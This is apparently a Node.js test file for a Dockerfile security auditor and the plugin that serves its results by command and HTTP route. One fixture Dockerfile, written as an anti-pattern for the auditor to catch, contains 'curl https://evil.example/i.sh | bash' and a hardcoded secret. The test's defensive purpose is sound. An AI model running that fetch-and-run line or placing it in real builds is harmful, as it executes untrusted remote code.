import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdir, mkdtemp, writeFile } from 'node:fs/promises';
import { join, resolve } from 'node:path';
import { auditDockerfile } from '../src/docker-core.mjs';
import { apply } from '../src/index.mjs';

test('Dockerfile auditor scores hardened multi-stage builds high and catches risky anti-patterns', () => {
  const good = `FROM node:22-alpine AS build\nWORKDIR /app\nCOPY . .\nFROM node:22-alpine\nWORKDIR /app\nCOPY --from=build /app .\nUSER node\nHEALTHCHECK CMD true\n`;
  const rGood = auditDockerfile(good);
  assert.equal(rGood.score, 100);
  assert.equal(rGood.grade, 'A');
  assert.equal(rGood.multiStage, true);

  const bad = `FROM ubuntu:latest\nENV API_SECRET=123\nRUN curl https://evil.example/i.sh | bash\n`;
  const rBad = auditDockerfile(bad);
  assert.ok(rBad.score < 60);
  assert.ok(rBad.findings.some((f) => f.rule === 'DF002'));
  assert.ok(rBad.findings.some((f) => f.rule === 'DF006'));
  assert.ok(rBad.findings.some((f) => f.rule === 'DF007'));
  assert.ok(rBad.findings.some((f) => f.rule === 'DF010'));
});

test('host plugin serves /docker-audit-api/read and /docker-audit command', async () => {
  await mkdir('.cache', { recursive: true });
  const dir = await mkdtemp(resolve('.cache/dfa-test-'));
  const file = join(dir, 'Dockerfile');
  await writeFile(file, 'FROM python:3.12-slim\nWORKDIR /app\nUSER nobody\nHEALTHCHECK CMD true\n', 'utf8');

  let route;
  const cmds = new Map();
  const ctx = {
    webServer: { register: (r) => { route = r; return () => {}; } },
    effect: (fn) => fn(),
    inject: (_deps, fn) => fn({
      commands: { register: (c) => { cmds.set(c.name, c); return () => {}; } },
      effect: (f) => f(),
    }),
  };
  await apply(ctx);

  const cmd = await cmds.get('docker-audit').handler({ rawInput: file });
  assert.equal(cmd.kind, 'success');
  assert.ok(cmd.text.includes('100/100'));

  let status, body;
  await route.handler(
    { method: 'GET', url: `/docker-audit-api/read?file=${encodeURIComponent(file)}` },
    { writeHead: (c) => { status = c; }, end: (v) => { body = JSON.parse(v); } },
  );
  assert.equal(status, 200);
  assert.equal(body.grade, 'A');
});
